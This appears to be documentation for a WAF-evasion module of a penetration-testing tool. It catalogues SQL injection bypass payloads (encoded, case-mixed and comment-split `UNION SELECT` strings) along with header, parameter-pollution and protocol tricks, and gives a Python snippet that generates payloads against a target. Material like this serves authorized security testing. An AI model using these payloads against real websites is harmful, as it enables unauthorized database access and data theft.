# WAF Evasion Techniques

## Overview
Comprehensive guide for bypassing Web Application Firewalls during authorized penetration testing.

## Supported WAFs
- Cloudflare
- Akamai
- AWS WAF
- Imperva/Incapsula
- F5 BIG-IP ASM
- ModSecurity
- Sucuri
- Barracuda
- FortiWeb
- Palo Alto

## Techniques

### 1. Encoding Bypass
- URL encoding: `%27%20OR%201=1--`
- Double URL encoding: `%2527%2520OR%25201%253D1--`
- Unicode: `\u0027 OR 1=1--`
- Hex: `0x27 OR 1=1--`
- HTML entities: `&#39; OR 1=1--`

### 2. Case Manipulation
- Mixed case: `uNiOn SeLeCt`
- Random case: each character random upper/lower

### 3. Comment Injection
- Inline comments: `UN/**/ION SE/**/LECT`
- MySQL version comments: `/*!50000UNION*/ /*!50000SELECT*/`

### 4. Whitespace Substitution
- Tab: `%09`
- Newline: `%0a`, `%0d`
- Null byte: `%00`
- Vertical tab: `%0b`

### 5. Header Manipulation
- X-Forwarded-For spoofing
- X-Original-URL override
- Content-Type switching
- Transfer-Encoding chunked

### 6. HTTP Parameter Pollution
- Duplicate parameters: `?id=1&id=2 UNION SELECT`
- Different encodings per parameter

### 7. Protocol-Level
- HTTP/0.9 fallback
- HTTP method override (X-HTTP-Method-Override)
- Chunked transfer encoding

## Usage in NeuroArtex
```python
from tools.evasion.waf_bypass import WAFBypass
waf = WAFBypass()
result = waf.detect_waf("https://target.com")
payloads = waf.generate_payloads("sqli", result["waf_type"])
```
